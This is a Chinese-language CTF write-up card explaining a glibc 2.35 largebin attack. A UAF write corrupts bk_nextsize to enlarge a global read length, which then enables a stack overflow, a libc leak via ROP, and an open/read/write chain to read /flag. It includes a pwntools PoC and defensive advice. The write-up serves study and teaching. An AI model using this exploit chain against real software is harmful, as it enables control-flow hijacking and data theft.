---
id: binary-pwn-heap-largebin-attack-global-read-length-stack-overflow-orw
title: glibc 2.35 沙箱堆题：UAF 写 bk_nextsize 打 largebin attack 改大全局 read 长度变量，栈溢出泄漏后 ROP ORW
type: scenario
domain: binary
path: binary/pwn/heap
technique: largebin-attack-global-read-length-stack-overflow-orw
tags:
- pwn
- heap
- glibc-2.35
- largebin
- large-bin-attack
- uaf
- stack-overflow
- rop
- orw
- seccomp
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1106
  verified_at: '2026-12-13T02:38:59+08:00'
  notes: 已对照原文与4图核对：UAF写bk_nextsize->largebin小者插入改book->栈溢出->ORW链一致；修正delete二次校验的描述（校验的是p[v2]非空而非p[v1]）
url: /docs/binary/pwn/heap/binary-pwn-heap-largebin-attack-global-read-length-stack-overflow-orw/
draft: false
kb_aliases:
- largebin attack 改全局长度变量
- largebin attack 解锁栈溢出
- UAF 写 bk_nextsize
- book 变量被改大
- glibc 2.35 largebin attack 实战
- seccomp ORW 堆题
---

## 一句话结论

在 glibc 2.35 的沙箱堆菜单题里，delete 的 UAF 允许向任意已释放块 `+0x8` 写 0x18 字节，恰好覆盖 largebin 块的 `bk`/`fd_nextsize`/`bk_nextsize`；把 largebin 中最大块的 `bk_nextsize` 改成"全局读长度变量 `book` - 0x20"后，再插入一个更小的 unsorted 块触发 largebin attack 的“小者插入”分支，`book` 被写成该块的堆地址（一个很大的整数），原本受 `book` 限制的 `read(0, buf, book)` 于是变成任意长度栈溢出——先 ROP 泄 libc，再在 seccomp 禁 execve 下用 open/read/write 读 flag。

## 原理

- **长度门闩**：`edit` 用 `read(0, buf, book)` 读入 32 字节栈缓冲区 `buf`，`book` 是全局变量且每轮被截断为 16 位使用（`book = (unsigned __int16)book`）。正常情况下 `book` 是已用块数（≤6），read 长度很小；只要把它改成大值，`buf` 立刻栈溢出，而函数尾部只有 `memcpy(dest, buf, strlen(buf))`，溢出发生在 `memcpy` 之前，返回地址可控。
- **UAF 写窗口**：`delete` 先 `free(p[v2])`，若继续选 "y"，可再向 `p[v1]+8` 写 0x18 字节（`v1≤4`；二次校验仍是 `!p[v2]`，而 p[v2] 已 free 但指针数组项未置空，故该检查恒过，p[v1] 内容不校验）。从块用户区 +0x8 开始正好覆盖：`bk`(+0x8)、`fd_nextsize`(+0x10)、`bk_nextsize`(+0x18)——这是 largebin 攻击需要的全部字段，无需整块回写。
- **largebin attack（glibc ≥2.31 的“小者插入”分支）**：largebin 中有一个较大的块 p1（本文 0x460 的 chunk），unsorted bin 中有一个更小的块 p2（0x440）；把 p1 的 `bk_nextsize` 篡改为 `target-0x20` 后，申请大于 p2 的块把 p2 归入 largebin。因 p2 小于 bin 中最小块，走：
  ```c
  victim->bk_nextsize = fwd->fd->bk_nextsize;              // = target-0x20
  fwd->fd->bk_nextsize = victim->bk_nextsize->fd_nextsize = victim;
  ```
  最后一步把 victim（p2 的堆地址）写到 `(target-0x20)+0x20 = target`。该分支不校验被篡改的 `bk_nextsize`，2.31 起新增的 `fwd->bk_nextsize->fd_nextsize != fwd` 与 `bck->fd != fwd` 检查都在“中间插入”分支，不在“小者插入”分支。
- **为什么选全局长度变量当 target**：largebin attack 写入的是**堆块地址**（0x55…），不是 libc 地址。这类大整数正好可以塞进“长度/计数/上限”字段并制造超大值；本题 p2 地址低 16 位为 `0x95b1`，写进 `book` 后 `(unsigned __int16)book` 仍是数万级，read 长度远超 32，栈溢出成立。
- **地址从哪来**：程序在菜单阶段提供一次 gift 地址泄漏；按本文二进制 `base = leak - 0x4010`、`book = leak + 0x40`，这一步只是把 PIE 基址与 `book` 的固定偏移换算出来，与 largebin attack 本身无关，但决定了 `target` 的准确值。
- **布局与限制**：create 最多 6 个块、size ≤0x500；构造只需 5 块：大块 p1（0x460）、guards 0x98、小块 p2（0x440）、guard 0x98、触发用的 0x460。guard 块防止 free 时与相邻空闲块/top 合并，保证 p1、p2 都能进入 largebin/unsorted。
- **收尾为什么是 ORW**：seccomp 只放行除 execve(59) 外的调用（`seccomp_rule_add(..., 59, 0)`），ROP 先 `pop rdi; got['puts']; plt['puts']` 泄 libc，再用 open/read/write 读 `/flag`；栈溢出本身在 `edit` 返回时即接管执行流。

## 触发条件

- glibc 2.31+（“小者插入”分支未做 bk_nextsize 校验的版本；本文 2.35），块大小落在同一 largebin（>0x400）。
- 存在写入已释放 largebin 块 `+0x18` 处的原语（本题是 free 后的 UAF 写 0x18 字节；堆溢出/编辑已释放块亦可）。
- 目标程序有一个控制后续 read/memcpy 长度且值越大越好的全局变量（本题 `book`），并且能算到其绝对地址（PIE/heap 泄漏）。
- 有可控的栈缓冲区溢出点，且 seccomp 等限制下存在可用收尾（ORW、SROP 等）。
- 能控制堆布局：至少一个 largebin 块 + 一个更小的 unsorted 块，并用 guard 块隔开防止合并。

## 利用步骤

1. 用 gift 泄漏算 PIE 基址与 `book` 地址：`base = leak - 0x4010`，`target = leak + 0x40`。
2. 布局：`add(0x450)`（p1）、`add(0x98)`（guard）、`add(0x430)`（p2）、`add(0x98)`（guard）。
3. `free(p1)` 后 `add(0x460)`（比 p1 大），把 p1 顶入 largebin（此时 largebin 只有 p1，`fd/bk/fd_nextsize/bk_nextsize` 自指或指向 main_arena）。
4. `free(p2)` 留在 unsorted bin；同时用 delete 的 UAF 写 `p1+0x8` 处的 0x18 字节：`b'a'*0x10 + p64(target-0x20)`，覆盖 `bk`/`fd_nextsize`/`bk_nextsize`，其中 `bk_nextsize = target-0x20`。
5. `add(0x460)`（大于 p2）触发 p2 插入 largebin 的“小者插入”分支，`*(target) = p2 地址`，`book` 变成大整数。
6. `edit` 发超长数据造成栈溢出：第一段 ROP 泄 `puts` 的 GOT 得到 libc 基址。
7. 第二段 ROP 按 seccomp 约束执行 open("/flag")/read/write 输出 flag。

## PoC

```python
# 省略 gift 解析与 add/dele/edit 封装（原文 exp 结构）
add(0x450)   # 0: p1, 稍大
add(0x98)    # 1: guard 防合并
add(0x430)   # 2: p2, 比 p1 小
add(0x98)    # 3: guard
dele1(0)     # free p1
add(0x460)   # 4: 大于 p1，使 p1 进 largebin
dele2(2, 0, b'a'*0x10 + p64(target_addr - 0x20))  # free p2，UAF 写 p1->bk_nextsize
add(0x460)   # p2 进入 largebin，*(target) = p2 地址（book 被改大）

# 栈溢出：先泄 puts GOT
edit(b'a'*0x28 + p64(pop_rdi) + p64(base + elf.got['puts']) + p64(base + elf.plt['puts']) + p64(base + 0x15e1))
puts_real = u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
libc_base = puts_real - libc.sym['puts']

# ORW（execve 被 seccomp 禁用）：open -> read -> write
orw  = b'a'*0x28 + p64(pop_rdi) + p64(0) + p64(pop_rsi) + p64(base+0x4090) + p64(pop_rdx) + p64(0x100)*2 + p64(libc_base+libc.sym['read'])
orw += p64(pop_rdi) + p64(base+0x4090) + p64(pop_rsi) + p64(0) + p64(pop_rdx) + p64(0)*2 + p64(libc_base+libc.sym['open'])
orw += p64(pop_rdi) + p64(3) + p64(pop_rsi) + p64(base+0x4090) + p64(pop_rdx) + p64(0x100)*2 + p64(libc_base+libc.sym['read'])
orw += p64(pop_rdi) + p64(1) + p64(pop_rsi) + p64(base+0x4090) + p64(pop_rdx) + p64(0x100)*2 + p64(libc_base+libc.sym['write'])
```

调试关键点：largebin attack 后 `book` 应等于 p2 的堆地址（本文 `0x...95b1`，低 16 位来自 p2 块头）；若 `book` 仍为小块数，检查 p1 是否真的在 largebin（`free p1` 后必须有一次更大的 malloc 把它顶出去）以及 UAF 写是否落在 `+0x18`。

## 变体与关联

- **原语卡**：[[binary-pwn-heap-largebin-attack-version-diff-smaller-insert-bypass]] 完整讲解 2.31 前后 largebin attack 的分支差异与 how2heap PoC；本卡是其“改全局读长度变量 → 栈溢出”的应用形态，触发条件/PoC/环境（沙箱、6 块上限、gift 泄漏、ORW）明显不同。
- **target 变体**：`mp_.tcache_bins`/`global_max_fast` 等上限字段、`_IO_list_all` 等指针字段（见 [[binary-pwn-heap-largebin-attack-mp-tcache-bins-stack-rop]]）、栈变量/返回地址；凡“大整数堆地址写入后能放大后续操作”的字段都适配。
- **UAF 写窗口变体**：若原语只能写 `+0x10`/`+0x18` 起，可与本卡同样只覆盖 `fd_nextsize`/`bk_nextsize`；若可整块回写，还可在同一块上伪造 fd/bk 走中间插入双写（2.31+ 需满足双链表检查）。
- **收尾变体**：seccomp 禁 execve 时用 ORW、SROP、mprotect+shellcode；Open 失败注意 fd 复用与 `/flag` 路径尝试。
- **信息泄露变体**：有 show 时 largebin 块的 fd/bk 直接泄 libc 与 heap base；无 show 时靠 gift/其他漏洞拿 PIE 或堆地址。

## 检测与防御

- **利用条件检测**：largebin 块的 `bk_nextsize` 指向非堆/非 main_arena 区间（如 PIE 全局变量附近）；UAF 写窗口命中已释放块 +0x8..+0x20；free 后指针未置空仍可被写。
- **修复**：free 后立即置空指针数组项；read 长度使用服务端可信值且在栈缓冲区容量内做上限校验；升级 glibc 至校验更完整的版本。
- **加固**：seccomp 只能限制收尾方式，不能阻止控制流劫持；开启 ASLR+PIE 同时消除 gift 类指针泄漏；对 `book` 等控制长度/计数的全局变量做写保护（RELRO/只读段/编译期校验）。
